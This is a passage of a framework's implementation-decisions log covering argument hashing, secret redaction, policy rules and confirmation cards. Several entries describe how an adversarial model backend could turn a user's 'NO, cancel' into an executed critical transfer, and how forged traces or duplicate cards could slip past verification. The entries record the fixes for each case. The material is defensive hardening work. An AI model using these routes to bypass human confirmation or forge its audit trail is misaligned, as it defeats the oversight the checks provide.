# Implementation decisions

Where the spec (`docs/SPEC.md`) is ambiguous or inconsistent, the implementation picks the simplest correct
behaviour and records it here. Format: `§section: issue → decision`.

## Foundation (canonical, candidates, context, spec, ballot, decision, validate, kinds/base)

- §3.1: "shortest round-trip decimal" does not say how integral floats print → integral floats print without a
  fraction (`1.0` → `1`), so equal JSON numbers hash equally in every port; `round4` rounds half-even on the
  shortest repr (`Decimal(repr(x))`, so `0.12345` → `0.1234`).
- §3.1/§3.10: "numbers in Decision and Trace are rounded" would also round argument values and costs → only
  probabilities, confidences, thresholds and gates are rounded; `call.arguments`, slot values and `usage.cost_usd`
  are emitted unchanged (the R5 decision shows `cost_usd: 0.000072`).
- §3.2: the spec uses `anchored` (§4.2.9, `jt.ListOf`), `tolerant` (§3.6 ordinal decoding) and `canon` (§4.2.6)
  but the key table omits them → they are accepted parameter-level `x-jev` keys. `emits` accepts
  `items, key, label, describe, types`.
- §3.2 precedence: for Python callables, `Annotated` markers are the lowest layer (below sidecars) while
  `@jt.tool(**keys)` counts as inline tool-level `x-jev`; a pydantic model's `json_schema_extra={"x-jev": …}` at
  model level is inline tool-level `x-jev`.
- §3.2 sidecar keys: list items are addressed `tool.list[]`, fields of item objects `tool.list[].field`; union
  branches add no segment. The structured form `{"tools": {...}, "sources": [...]}` also carries source
  registrations. Tool names may contain dots, so an entry belongs to the longest tool name that prefixes it.
  Annotations (sidecar, hints, MCP `_meta`) for parameters that do not exist are errors.
- §3.2 `intent` default: the *first sentence* of the description (first letter lowercased unless the first word is
  an acronym, trailing period removed); without a description, the humanized tool name.
- §3.2 `noun` default: `"the " + description` would give "the the recipient's…" for the §13 descriptions → the
  description phrase is used as is when it starts with `the/a/an/your/this`, else `"the "` is prepended; without a
  description, `"the " + humanized name`.
- §3.3.1 row 11: matching *descriptions* against source tags would turn `subject` ("The subject line of the email")
  into an email reference whenever a contacts source provides `email` → only the name, its derived tags
  (`*_account` → `account_id`, `*_id` → prefix, `path/file` names) and the format are matched.
- §3.3.1 row 1: `readOnly` → `derived`; `writeOnly` or an exact secret name (`password, token, api_key, apikey,
  secret, credential`) → `secret`.
- §3.3.1 rows 5/7: temporal names match exactly or by suffix (`*_at`, `*_date`, `*_time`); ordinal names match any
  name token (`priority_level`). Row 10 also maps `^[a-z]{2}$` + "language" to `iso639`.
- §3.3.1 rows 12–13: objects deeper than 3 levels or without properties become a `record` with no children
  (marked weak); list items get the path segment `"[]"` and share the list's qpath; union branch leaves get the
  qpath segment `b<i>` so two branches may share a property name.
- §3.3.1: an `x-jev.source` on an inferred span makes it a `ref`; a source declared on a list applies to its items;
  lists default to `anchored` when their items are `ref`.
- §3.3.1: a `default: null` on an optional slot means "omit" (NOT_STATED decodes to `⊥omit`, no probe).
- §3.3.1 stakes: text slots whose names are not listed default to `content`; other kinds use the key-table rule
  (`subject/title/query/label` cosmetic, `body/message/content/text` content, else identity).
- §3.3.1 extractors: `ipv6` and `hostname` formats use `regex:` extractors (the extractor vocabulary has no names
  for them).
- §3.3.2: several explicit MCP hints → table order: `readOnlyHint` (read), then `destructiveHint` (critical), then
  `openWorldHint` (external); the invitee rule applies only to verb-derived `write` tiers. (Amended: `destructiveHint`
  first, and `readOnlyHint` never lowers the name's tier — "§3.3.2 readOnlyHint never lowers the name's tier".)
- §3.4.2: "history (trusted origin only)" → a `history` candidate is admitted only if its `origin` channel is also
  admitted (or trusted); critical-tier quantity/money slots allow `user` and `registry`. (Amended: a missing origin
  is traced, not trusted — Review fixes, "§3.4.2 / §4.2.1: history candidates inherit a traced origin".)
- §3.4.3: collisions → a display equal to a reserved sentinel (after casefold) gets ` (value)`; a duplicate of an
  earlier label gets ` (2)`, ` (3)`…; slug numbers count from 1 in input order. When a label cannot show the whole
  value (elided path, slug), `text` gets `Full value: "…"` (≤ 400 characters in total).
- §3.5.1: `state.system` (with `include_system`) is placed after `user`; loop sections are present in loop mode
  *and* whenever the context has observations, so widen/fill/resume rounds of a loop step see the same state.
  `history` holds every user/assistant text turn except the latest user message.
- §3.5.2: digit-only and `m<N>` segments are reserved too, as are `authorized`, `joint` and `done_after` (they
  would collide with tool-level ids). The validator checks charset/structure (records legitimately use
  `T.P.m0.field`), not the full family grammar.
- §3.5.3/§5.2: within a slot, families follow §5.2: the slot's own families first, then `present`, then `rev`
  (`ballot.FAMILY_ORDER`).
- §3.5.7: to make Ballot → JevRequest a function of the Ballot alone, sentinel entries carry their `text` (plus
  `value`, `late`, `channel`, `display` for defaults); `decodes_to ∈ {missing, uncovered, excluded, omit, default,
  no_tool, unsupported, done, other, cancel}`. `criteria_null` means "this Noul is sent without criteria". Question
  documents add `criteria` (Noul), `levels` (Score) and `meta` (resolver decode data); `calls` is always explicit.
- §3.5.6 rule ids: `choice.options, label.grammar, label.reserved, label.unique, description.length,
  instructions.length, accept.candidate, qid.grammar, qid.unique, call.questions, call.tokens, value.schema`.
- §8.7 fallback for backends rejecting object instructions: `question` then one `<Key>: <canonical JSON>` line per
  other key (canonical JSON instead of Python's ASCII-escaping `json.dumps`, so every port can reproduce it).
- §3.6: a late-bound default (`default_from: "from_account.currency"`) cannot pool at decode time → its mass sits
  on the bottom `⊥default` until the orchestrator calls `SlotResult.bind_late_default(value, …)`.
- §3.6/§3.10 alternatives: up to 3 real runner-ups with p ≥ 0.01, most probable first.
- §3.10/§6.5: `‖` is plain concatenation: digest = `sha256(trace_id + name + canonical(arguments))[:16]`, shared
  by `call_jev_…`, `idem_…` and `toolu_jev_…` (the spec's examples show the same hex for call id and key). Native
  `tool_calls` entries are `{id, name, arguments, idempotency_key}`; the proposed `call` is `{name, arguments}`;
  `x_jev` of confirm/clarify messages is `{outcome, options, pending_id, trace_id}`. `DecisionIds.derive(*parts)`
  gives `dec_/tr_/pnd_` ids sharing one digest of the parts joined by `\x1f`.
- §4.2.2: named catalogs are always shortlisted to mentioned ∪ context-preferred members (R3 shows only
  `{CHF, EUR}` although ISO 4217 has < 252 codes); explicit enums are sent whole up to 252 members. Short all-caps
  codes match case-sensitively (so "all" never selects the currency `ALL`). Catalog data files are JSON arrays of
  `{"value", "text"?, "aliases"?}` under `jevtools/extract/data/<name>.json`; `iana_tz` comes from `zoneinfo`.
- §9 `schema.py`: `multipleOf` uses decimal arithmetic on the shortest repr (0.07 is a multiple of 0.01, unlike
  float-based validators); formats are asserted.
- §9 `constraints.py`: `check()` returns `True` (satisfied), `False` (violated) or a reason string (not
  evaluable); only `True` is feasible. Numeric coercion applies to ordering operators or when one side is a real
  number (ids like `"0123"` compare as strings); date-only strings compare as dates.
- §7.1 callables: a parameter named `idempotency_key` is never a slot (the executor passes it, §6.5); Google- and
  Sphinx-style docstring parameter descriptions become schema descriptions.
- §9: TOML on Python 3.10 needs `tomli` (a conditional dependency since the final merge, see the last section);
  `Policy.from_toml(path)` reads a file and `Policy.from_toml_text(text)` parses content.
- §3.10 Decision repr (2026-12-08): pydantic's full repr ran to about 33 KB for one clarify (it embeds the whole
  trace and the pending handle) → `Decision.__repr__` and `__str__` are one line: `repr` is
  `Decision(outcome=…, rule=…, call=…, C=…, bottleneck=…, decision_id=…, pending_id=…)` (the bottleneck and pending
  id only when set; no trace id, which shares the digest), `str` the log line
  `execute P9.read.execute get_weather(city='Zurich', unit='fahrenheit') C=0.92 [dec_…]`. The call shows its record
  arguments (`ToolCall.redacted_arguments`, every hidden profile secret scrubbed before formatting) clipped to
  `CALL_TEXT_MAX` (120) characters after it. `__repr_args__` is unchanged but for the bottleneck, so rich and
  devtools still show every field, redacted; `ToolCall` and `Pending` keep their reprs. Leak tests read every record
  through `tests/support.record_texts`, field view included.
- §3.10 / §14 explain is a record (2026-12-08): `Decision.explain(policy=None)` renders the trace's account
  (`jevtools explain`), or without a trace the same sections from the decision's own fields, then the prompt (its
  kind, text and option ids), the pending id with its expiry and the handoff text's length. It reads only redacted
  sources (the trace, redacted at build; `Decision.slots`, outward at build; the call's record arguments) and scrubs
  each value fragment it takes from the decision (prompt, call, slot values, bottleneck) with the hidden profile
  secrets, never the computed numbers or ids, so a usage count equal to a hidden PIN is printed. It never prints the
  handoff text, option texts, the pending handle's options or state, or executable arguments. It never raises on a
  decision: an unreadable trace is explained without (the header says so).
- §3.10 / §14 a decision without its record view (2026-12-08): `model_validate(model_dump())` (a JSON queue,
  LangGraph state) drops `Decision._hidden` and `ToolCall._shown`, private attributes, so a rebuilt decision's call
  printed a guessable profile secret the original hid → `Decision._hidden_known` (set by `hide()`, which the router
  always calls; never serialized, no protocol change); without it `repr`, `str` and `explain` show the call from the
  trace (redacted at build) or as `name(N argument(s) not shown)`, the bottleneck only from the trace, and no prompt
  text. `model_copy` and pickle keep the record view. `to_doc(redacted=True)` on a rebuilt decision has the same hole
  (closed below, 2026-12-09). Amended (review of op/integrate): the field view rich and devtools show
  (`__repr_args__`) gated every scrub on `_hidden` and so printed the rebuilt call, `tool_calls`, the prompt and the
  pending handle as written → without the record view it shows each call as `repr` does (an emitted call other than
  `call` as `name(N argument(s) not shown)`), the prompt's kind and option ids with no text, no handoff text, the
  bottleneck slot only from the trace, and of the pending handle only its id and option ids. `repr` of the rebuilt
  `Pending` itself has the same hole as `to_doc(redacted=True)` (closed below, 2026-12-09).
- §3.10 / §14 the record documents of a decision without its record view (2026-12-09): `to_doc(redacted=True)` (the
  adapters' metadata) and the plain document of a card or refusal (a record too) of a rebuilt decision showed the
  call's profile secrets (a rebuilt call redacts only its secret paths, so a secret beyond guessing in another slot
  too) and a guessable one in the prompt; `repr` of a rebuilt `Pending` showed its call's; a feedback row of a
  rebuilt decision kept the call's arguments the same way → no serialized field is added and `_hidden_known` is not
  persisted (no protocol change, golden bytes unchanged): those records fail closed as `repr` does. Each call
  (`call`, and the emitted call with its id) is the trace's record of it (redacted at build); without one, and for any
  other emitted call, `{"name", "arguments": {}, "arguments_not_shown": N}` (ids kept on `tool_calls` entries; the
  count only when N > 0; no argument key either, since a check refusal's key may be a secret). The prompt is
  `{"kind", "text": NOT_SHOWN, "options": [{"id", "text": NOT_SHOWN}]}` (the trace never holds the prompt text); the
  bottleneck `{"slot": <the trace's outcome bottleneck, else NOT_SHOWN>, "shape"}`; `pending_id`, slots, gates and the
  rest are as before (redacted at build). The document keeps the normative keys and their order; the extra key sits
  only in a call the record cannot show. The executable document (execute, not `redacted`) is unchanged.
  `Pending.hide` sets `Pending._hidden_known`; without it `repr` is `Pending(pending_id, kind, expires_at, options)`,
  the option ids sorted and `kind` `confirm` (an option confirms), `mark` (a pending store's mark) or `clarify`. A
  feedback row of a rebuilt decision takes the trace's arguments, else none. A decision built by hand has no
  record view either (`hide(())` gives it one). The router always calls both `hide`s, so its decisions, their
  handles, and copies of them (`model_copy`, `copy.deepcopy`, pickle) print byte for byte what they did. Amended
  (review of op2/records, 2026-12-09): the rebuilt call itself still printed its secrets (`str(decision.call)`,
  `repr(decision.tool_calls)`, the call of a rebuilt `Pending`, `redacted_arguments` and with it the MCP adapter's
  `to_observation`), guessable or not → `ToolCall._shown_known` (set by `ToolCall.build`, which the router always
  uses; kept by copies; never serialized); without it `str` is `name(N argument(s) not shown)`, `repr` shows
  `arguments={}` and `arguments_not_shown=N`, `redacted_arguments` is `{}` and `redacted()` holds no argument, and a
  decision's records treat such a call as they treat a decision without its record view. `to_observation` takes an
  emitted call's arguments from the trace (redacted when it was built) when the call has lost its view, else none
  (amended: "§6.4 the MCP observation of a call without its record view keeps its arguments too": else the call's
  own, hidden with the host's `context=`, and without it a `UsageError`);
  the trace's own redaction starts from the secret paths for such a call (the redactor hides every profile secret
  anyway). A `ToolCall` built by hand (the constructor, not `build`) has no view either. LangChain: `confirm_node`
  showed the human a blank card (every text `NOT_SHOWN`) for a rebuilt decision and sent a click as the option id,
  which the resume's click grammar (texts first) could read as a value option whose text reads like it (a click on
  "Something else", id `other`, bound a value `other`) → `to_ai_message` of a decision without its record view puts
  its prompt as the requester sees it (what `content` and `to_openai_message()["x_jev"]` show, no record) in
  `additional_kwargs["jev_prompt"]`; `confirm_node` fills each text the metadata does not show from it (the prompt
  text else from `content`), else a fixed option's fixed text (`other`, `change`, `cancel`, `yes`, `no`), and sends a
  click as that text, as on a router-built card; only an option no part of the message names (a message stripped of
  `additional_kwargs`) is sent as its id. The interrupt of a rebuilt card is then the requester's card; that of a
  router-built card was left as the record view (amended: "§3.5.1 / §14 `confirm_node` shows the requester's card";
  amended again: "§3.5.1 / §14 the requester's card stays out of the message", which keeps it in process memory).

## Engine (plan, decode, confidence, policy, prompts, trace, backends, router)

- §3.8.2 rule ids: `P0.backend.fail_closed`, `P1.tool.no_tool`, `P2.tool.unsupported`, `P3.safety.refuse`,
  `P4.safety.not_authorized`, `P5.tool.ambiguous`, `P6.tool.not_speculated`, `P7.slot.shape`, `P8.consistency`,
  `P10.loop.done`, and `P9.<tier>.<band>` (as in the spec's `P9.external.confirm_band`) with bands `execute`,
  `confirm_band`, `capped` (a gate or cap kept an execute-level C at confirm), `confirm_always`, `confirmed` (user
  confirmation, §3.8.5) and the shape-routing bands `ambiguous`, `missing`, `diffuse`. (Amended: the Router's bands
  `test_double` and `click_required`, "§3.8.5 a critical card needs a click" below.)
- §3.8.2 P10: `DONE ≥ 0.5` is checked right after P2 (P3–P9 presuppose a tool, and P5 would otherwise turn a
  confident DONE with a close runner-up into a tool menu). The post-execute `done_after ≥ 0.8` check belongs to the
  loop (`policy.loop_done`); `done_after` is exposed in `Decision.gates`.
- §3.8.2 P5: the tool menu is offered only when both top labels are real tools (a sentinel in the pair →
  escalate / clarify(open), with the fixed text "What would you like me to do?"); `call_map_disagrees` always yields
  the menu between `t*` and `t_S` (§3.7.4 "forces CLARIFY between the two tools").
- §3.7.4: `call_map_disagrees` is raised only when `t*` was speculated; otherwise P3/P6 could never fire as long as
  any other tool was speculated.
- §3.8.2 P9 hysteresis: a threshold is cleared iff `C − τ ≥ h` (`|C − τ| < h` takes the safer side; equality
  clears). Gates (authorized, content accept, critical channels and `require_present`) and caps all cap an
  execute-level C at confirm (`capped`). In shadow mode an execute is returned as confirm (cap `shadow`).
- §3.8.2 P8: besides the three spec flags, decode-time `infeasible` (no feasible top-3 combination, or a final
  constraint fails) and `schema_invalid` (assembled arguments fail the JSON Schema) route to P8 (menu on the
  bottleneck), as §3.6 rule 4 asks for CLARIFY on the bottleneck.
- §3.6 rule 4: zero-mass values are not MAP candidates; constraints over a slot whose elected value is a bottom are
  skipped (that slot's shape routes the call); constraints that cannot be evaluated count as violated (fail closed).
  Late-default slots (`currency ← from_account.currency`) join the enumeration with their pooled mass per sibling
  choice, so the MAP is joint over the pair.
- §3.6 rule 5: a value whose late binding or schema check fails loses its mass (error, removed — not moved to a
  sentinel, never renormalized) and the next value is elected (flag `late_binding_failed`). Recipe evaluation is
  delegated to `jevtools.kinds.late.late_bind` (placeholders via `fill`, `derive` with money quantized to the source
  row's currency); the spec's list-only form `{"placeholders": ["to.first_name"]}` is mapped to `fill` by marker
  order, and a `⟨…⟩` marker left after substitution is an error (never emitted). The pre-substitution value is kept
  as `late.template`, so late binding is recomputed after a click (a new recipient's first name). (Amended for text
  slots: Review fixes, "§3.6 rule 5 under the family rule".)
- §5.2 joint: a candidate is anchored when its channel is `user` or its `prov` has `anchor`/`mention`; a slot
  without anchored candidates contributes all of them. The `enum` resolver sets `prov.anchor` on members named in
  the user's words, so R3's currency contributes only CHF and the joint Choice has the spec's 6 options.
  Combinations that definitely violate a constraint among the group's slots are dropped; groups with fewer than two
  slots are skipped; qid `T.joint` for one group, `T.joint.<i>` for several.
- §5.5: exceeding `max_questions` also counts as over budget (the question cuts run before splitting). Cut 3
  re-plans every pool with `policy.pools.ref_k = 20` (resolvers read it). The only state cut implemented is dropping
  the oldest `history` turns (keeping pinned-entity turns needs the entity store).
- §5.6: a 422 whose `loc` names questions drops those questions' whole slot families (tool-level questions alone)
  and re-sends only the failed calls, once; a `loc` on `tool`, `reply` or outside `questions` fails closed (P0).
  (Replaced: Review fixes, "§5.6 422 isolation" — gate questions fail closed, a dropped slot decodes as ⊥missing.)
  The round record keeps the trimmed Ballot. `retries` in call records is `null` (the backend interface returns only
  the response).
- §3.8.5 clicks: `ok` always confirms; `pick:`/`alt:` options confirm in tiers ≥ external (they show complete calls);
  a confirmed call executes when C clears the tier's confirm threshold (read tier: execute threshold), caps do not
  block a human confirmation, TOCTOU still runs. A clicked slot gets factor 1 even for composite slots. Menus offer
  whole-slot values only (a list part's values would need resolver support). A tool-menu click runs one new round
  with that tool named (earlier answers are not reused); `cancel` → abstain (`P1.tool.no_tool`, reason
  `cancelled`); a pending not held in memory, or expired, is safely re-compiled. (Amended: Review fixes, "§3.8.5
  confirmations are tied to the confirmed call", "a click keeps the value's origin", "short replies", "Resume on a
  router serving another tool list".)
- §3.8.5 free text: `CANCEL ≥ 0.5` in the reply Choice ends the card as the `cancel` click does (abstain,
  `P1.tool.no_tool`, reason `cancelled`); an option `≥ 0.5` binds its value with `p = P(reply)` (or confirms / picks
  the tool). A passthrough slot is bound verbatim after decoding (its questions are still asked in the resume round).
  (Amended: a confirmation holds only for the confirmed call — Review fixes; a reply read as CANCEL is terminal —
  "§3.8.5/§3.9 a reply read as CANCEL" in "Check cards and the rest of the router"; a reply read as `ok` does not
  confirm a critical card — "§3.8.5 a critical card needs a click" below.)
- §3.8.5 a critical card needs a click (2026-12-05; the owner's decision): a free-text reply that the `reply` Choice
  reads as a critical card's `ok` (`p ≥ 0.5`) confirmed the card, so a wrong or adversarial Jev could run an
  uncertified transfer after the user wrote "NO, cancel" (R3: `P9.critical.confirmed`). The spec's free-text resume
  (§3.8.5) binds a reply's reading like a click; for a confirmation of a critical call that departs from it → a
  confirmation counts as the user's only when it is a click: `Router.resume(pending_id, selection=...)`, or a reply
  that code maps to an option (`prompts.parse_short_reply`: an option text or id, an option number, `yes`/`ok`/`send`
  or `cancel`; the adapters' replies, LangGraph `confirm_node`'s `{"selection": id}` sent as the option text, and the
  proxy's chat replies all go through it). `Guard`'s held calls and `GuardedToolNode`'s interrupt are answered by the
  host, not resumed through the router, so they are unchanged. A free-text yes to a `Router.check` card ("A free-text
  yes to a Router.check card binds exactly the values the card showed", 0.2.0) is Jev's reading too (`_confirming`
  reads the resume round's `reply` Choice), so it falls under the rule; `yes` alone is a click there as everywhere.
  The setting is per tier, `tiers.<tier>.reply_confirms` (TOML `[tiers.critical] reply_confirms = true` opts back in;
  default `true` for read, write and external, `false` for critical). When it is off, a decision whose confirmation
  came from the reply (`_Session.confirmed_by_reply`) and that the policy would execute as `P9.<tier>.confirmed` is
  decided as if unconfirmed (`policy.require_click`): what would still execute does (a certified critical tier's
  `P9.critical.execute`: the call's own standing, not a confirmation); anything else is the same card again, outcome
  `confirm`, the same call, rule `P9.<tier>.click_required`, cap `click_required`, with the card's text followed by
  `To go ahead, choose "Confirm" or reply "yes" on its own.` (`templates.CLICK_REQUIRED`). Certification does not
  lift the rule: it counts labelled requests, not readings of replies to cards. The card gets a new `pending_id`, as
  every decision does (ids derive from the rounds; the old card was consumed by the reply in the pending stores, and
  the Router forgets it, see the review entry below), so a click on it is verified with `card=` the reply's trace
  like any click. A reply read as `cancel` still cancels,
  and one read as a change (a runner-up, another tool) still binds it: the new call is not the card's, so it was
  never confirmed. `require_click` is applied by the Router (before the test-double cap, which then has nothing left
  to cap), not by `evaluate`, because the policy input does not say how a call was confirmed and a new field would
  change every stored policy input. `jt.verify` replays it: a confirmed policy input on a trace with rounds is a
  reply's (a click has no rounds; `redecode` checks that the reply confirmed), so a stored
  `P9.critical.confirmed` execute on such a trace fails `policy`. The new policy field changes the default policy's
  hash, so every golden case's `policy.sha256` and the ids derived from it moved, and, in R6, the context and Ballot
  hashes that hold those ids (the loop's step-2 context carries step 1's call id); nothing else in them did. τ²
  (`bench/tau2_agent.py`): both agents resume a card with the simulated customer's message as a free-text reply.
  A bare "yes" is still a click, but a longer yes ("Yes, please proceed.") to a critical card now brings the card
  back, saying to reply "yes", and the customer must answer once more. By name inference, retail's order changes
  (`cancel_pending_order`, `modify_pending_order_*`, `modify_user_address`, `return_…`, `exchange_…`) and airline's
  `cancel_reservation` are critical. The guard agent's held `C2`/`C3` cards (`--guard-verify off`) are emitted by
  its own `approves()` and are unaffected; with `--guard-verify on` its cards are resumed like the full agent's. The
  effect on reward is not measured yet (a live run). Tests:
  `tests/unit/test_critical_click.py`;
  `tests/serve/test_app.py::test_a_free_text_yes_to_a_critical_card_needs_a_click_on_a_real_backend`;
  `tests/property/test_fail_closed.py::test_critical_tier_executes_only_after_confirmation_while_uncertified`,
  `::test_a_free_text_reply_never_executes_an_uncertified_critical_card`,
  `::test_a_click_and_a_reply_both_reach_a_critical_card`,
  `::test_evaluate_a_reply_never_confirms_an_uncertified_critical_call`.
- §3.8.5 a critical card needs a click, review (2026-12-05; two adversarial reviews of the entry above):
  (1) The answered card stayed live in a `Router` used directly (`Router.resume`): the pending stores claim and
  forget a card, but `Router.pendings` / `_live` kept it, so after the reply the user could click the old card and
  the card that came back, and the same transfer ran twice under two idempotency keys (each click's key derives
  from its own decision) → when a resume re-presents the call as `P9.<tier>.click_required` under a new id, the
  Router forgets the card the reply answered (`Router._build`). A click on its id raises `unknown pending id`; the
  spent `Pending` object itself recompiles a fresh decision (never an execute). Other resumes are unchanged (a
  repeated click on one card keeps its one key).
  (2) `TierPolicy.reply_confirms` defaulted to `true` on the class, so a critical tier built in Python without the
  key let replies confirm → the field is `bool | None`, `None` meaning the tier's default (`Policy.reply_confirms`:
  off for critical, on elsewhere); `TiersPolicy`'s defaults set it on every tier, so the default document and its
  hash are unchanged. Appendix B: the default `policy.toml` gains `reply_confirms` under each `[tiers.<tier>]`
  (`true` for read, write and external, `false` for critical), in that position after `auto_execute`; a port must
  include it to reproduce `Policy().sha256` (`sha256:2b624e68…`) and the golden ids derived from it. SPEC Appendix B
  is quoted verbatim and is not edited.
  (3) `jt.verify` (§3.9 step 6, "the policy (same version)"): a trace citing another policy version was reported
  `policy: SKIP`, and a skip passes, so a forged execute on a reply with `trace.policy.version` edited verified; no
  hash covers `trace.policy`. → the policy is replayed only when the trace cites the given policy (default
  `Policy()`) by hash and version (`trace._other_policy`): the version of the same hash differing fails; another
  policy is not replayed, and an execute under it fails until that policy is passed (`verify(policy=...)`), any other
  outcome is reported SKIP as before. An execute without a policy input fails unless it is `Router.check`'s grounded
  call (`C2.check.grounded`, the only one the router records without one) of a non-critical tool (the tier needs the
  catalog: SKIP without it) (`trace._check_grounded`). `decision` checks `policy_input.tier` against
  `composition.tier`, which needs no catalog, so relabelling a forged critical execute as `P9.external.confirmed`
  fails without the catalog too. Residual: verify tells a reply from a click by the rounds, so a forged execute whose
  reply round is removed reads as a click and is caught only with `card=` (as any click: SKIP without it).
  (4) `jt.verify` failed the honest traces of the stock R3 reply and of the click on the card it brought back
  (`currency: p differs`): R3's currency is CHF .95 plus `NOT_STATED` .02, the late default from the account; the
  router's resume round has the account rows, the replay of a round that is not rebuilt does not (amends "§3.9
  verify with a context on a round that was not rebuilt" in "Review fixes") → with a context, a resume round's
  replay takes the rows of a `default_from` sibling from a compile of that context, keeping only candidates whose
  label the stored round offered at the same value (`trace._sibling_rows`); without them (no context, or a row the
  compile lacks) a late default that stayed unresolved is reported unchecked when the binding is the replayed value
  at the replayed `p` or that `p` plus the late default's mass, and compared otherwise
  (`trace._rowless_late_default`). The reply's own context is the card's conversation plus the card's text (an
  assistant turn) and the reply; a click on the card it brought back verifies in full with it and `card=`, and is
  reported unverified (SKIP) with any other.
  (5) The strengthened I7 property never reached `click_required` in the default profile (60 examples) → half its
  conversations are the A3 attack itself (`critical_moves`: a free-text first reply on a backend that reads every
  reply as `Confirm`); with `require_click` stubbed out it now fails in the default profile.
  Tests: `tests/unit/test_critical_click.py::test_the_answered_card_is_spent_when_it_comes_back`,
  `::test_a_critical_tier_built_by_hand_needs_a_click_too`, `::test_both_honest_paths_verify` (stock R3),
  `::test_a_forged_execute_cannot_skip_the_policy_replay`, `::test_a_forged_execute_without_its_policy_input_fails`,
  `::test_a_forged_tier_fails_without_a_catalog`, `::test_a_forged_execute_recast_as_a_click_needs_the_card`;
  `tests/property/test_fail_closed.py::test_critical_tier_executes_only_after_confirmation_while_uncertified`.
- §3.8.5 a critical card needs a click, review (3) (2026-12-05; the integration review of 0.3):
  (1) Amends review (2)(1): the spent card's kept `Pending` object still resumed. A click on it recompiled a fresh
  decision, and a free-text reply on it re-presented the call under another new id; either raised a second live card
  for the same critical call, and a click on each ran it twice under two idempotency keys → the Router keeps the
  ids it forgot as spent (`Router._spent`, answered id → the id the card came back under, at most `LIVE_MAX`), and
  `Router.resume` raises `KeyError` ("was answered … resume that one") for such a handle, by id or as an object, for
  a click and for a reply. Raising the same card again (the same request decided once more, the same id) makes it
  live again. Residual: the set is the router's memory, so a kept handle resumed in another process, or after a
  restart, still recompiles there (THREAT_MODEL §6); the pending stores consume a card when it is resumed and are
  not affected.
  (2) Amends review (2)(4): without a context the replay has no row for the `default_from` sibling, and when the
  late default carries most of the mass (an unstated currency) the replay is a bottom (`⊥default`, or `⊥missing`
  after `decode._drop_late`), while the router bound the row's value at its own mass plus the late default's. Such
  honest card, reply and click traces failed `redecode` → `trace._rowless_late_default` also accepts a bottom replay
  whose bottom is the late default when the binding's `p` is its value's replayed mass plus the late default's, and
  reports the value unchecked (SKIP), never passed; any other `p` is compared and fails.
  (3) `decision` checked `policy_input.tier` against `composition.tier` only when both were set, and the composition
  recomputes `C` only for a set tier: a forged critical execute on a reply with both tiers nulled replayed as the
  external tier (whose replies confirm) and passed without the catalog, with any `C` → an execute of a tool fails
  `decision` unless both its policy input and its composition record a tier (the router records the tool's own in
  both).
  Tests: `tests/unit/test_critical_click.py::test_the_answered_card_is_spent_when_it_comes_back`,
  `::test_a_spent_cards_kept_handle_cannot_raise_a_second_live_card_by_reply`,
  `::test_honest_paths_verify_when_the_late_default_carries_most_of_the_mass`,
  `::test_a_forged_execute_with_both_tiers_nulled_fails_without_a_catalog`;
  `tests/unit/test_critical_click_secrets.py::test_the_card_that_comes_back_omits_a_field_only_another_tools_secret_slot_makes_secret`
  (pins the merge's `_bindings(td, self.catalog)` in the confirm card).
- §3.8.5 a critical card needs a click, review (4) (2026-12-05; the fourth review of 0.3):
  (1) `_spent` was written only when a reply's card was built, after the reply round's Jev await, and a resume took
  no claim on its id: two replies to one card resumed at once (`asyncio.gather` of two `aresume`, two threads) each
  brought the card back under its own id, both stayed live, and a click on each ran the call twice under two
  idempotency keys → `Router.resume` / `aresume` claim the pending id while they run (`Router._claimed`: a lock and a
  set of ids); a second resume of the id meanwhile raises `KeyError` before it asks anything, and once the first has
  finished the answered id is spent. This holds for every resume, not only a critical card's: two concurrent clicks
  on one card run one resume and refuse the other, where both used to return the same execute (the `Agent`, and
  `decide_turn` through its store, already serialize resumes and are unchanged). When a card comes back for an id
  another reply had already brought back, that earlier card (and any card it came back as) is spent too
  (`Router._spend`).
  (2) The same request decided again raised the answered card again under its own id (`_remember` dropped it from
  `_spent`), while the card the reply had brought it back as stayed live: a click on each ran the call twice under two
  keys, directly and through `decide_turn` with a pending store → raising an answered card again spends the card it
  came back as (and the cards that one came back as): its id and a kept handle of it raise `KeyError`. A
  `decide_turn` that resumes a stored copy of that card raises too (the proxy answers it as an error, or forwards
  it), so the conversation goes on from the card shown last.
  (3) Only the catalog ties an execute's tier to its tool: a forged critical execute whose tier was relabelled in the
  policy input and the composition alike, with `C` recomputed for that tier, passed without `catalog=` → an execute of
  a tool verified without the catalog (or of a tool the catalog lacks) fails `policy`; a non-execute is replayed as
  before. `jevtools verify` without `--catalog` therefore fails every execute of a tool. Independently, a
  composition that names a calibrator skipped the `C` recomputation, so `C` was free with or without the catalog →
  `verify(calibrators=...)` (CLI `--calibrators policy.calibrators.json`) recomputes a calibrated `C` as
  `confidence.finalize` does (by tier; the calibrator's name must be the one recorded); without it an execute fails
  `composition` and any other outcome reports it unchecked; a calibrated `C` above `W` fails either way.
  (4) A trace whose decode tail starts with a resume (or re-plan) round was re-decoded with whatever context it was
  given, that context's rows included, and `redecode` passed; no Ballot hash ties such a round to the context, as the
  first round's rebuild does → a context whose `context_sha256` is not the trace's is left out of such a re-decode
  (the late value it would supply is reported unchecked, SKIP), as a click's card context already was
  (`_card_context`). `test_both_honest_paths_verify` now passes the reply's own context for the reply's trace.
  Tests: `tests/unit/test_critical_click.py` (the "fourth review" section).
- §3.8.5 a critical card needs a click, review (5) (2026-12-05; the fifth review of 0.3):
  (1) Only a `click_required` card spent the answered one: a reply Jev read as neither ok nor cancel (OTHER, or
  `Confirm` below 0.5) brought the same critical call back as a new `confirm_band` card, the answered card stayed
  live, and a click on each ran the transfer under two idempotency keys (on main too) → a card a reply resume raises
  for the same call as the card it answered spends that card (`Router._build`, `came_back`). (2) The reply turn sent
  again after its card came back found the answered card consumed and decided the conversation afresh, so a second
  card of the call stayed live beside the first, and `yes` on each executed → the router keeps the call each live card
  shows (`Router._call_of`: requester, tool, arguments digest; memory only), and claiming a card for a resume spends
  every other live card of the same call and requester, while a resume of one is refused while another card of its
  call is being resumed (`Router._claimed`). So of two cards of one call only the first answered runs it, whichever
  path raised the second; the "conversation asked twice" twins the pending stores link are unchanged. Routers in
  other processes share none of this (THREAT_MODEL §6): a pending store links cards by conversation and
  `pending_id`, not by call, since a call key in the store changed every store's record layout. (3) Without a
  catalog, `Router.check`'s grounded path (`C2.check.grounded`, no policy input) reported the tier unchecked and
  passed, so a critical execute forged into a grounded call verified (its composition still recorded `critical`) → a
  grounded execute whose composition records the critical tier fails `policy`, and any grounded execute fails without
  the catalog, as one with a policy input does. (4) With `calibrators=`, a composition that named no calibrator was
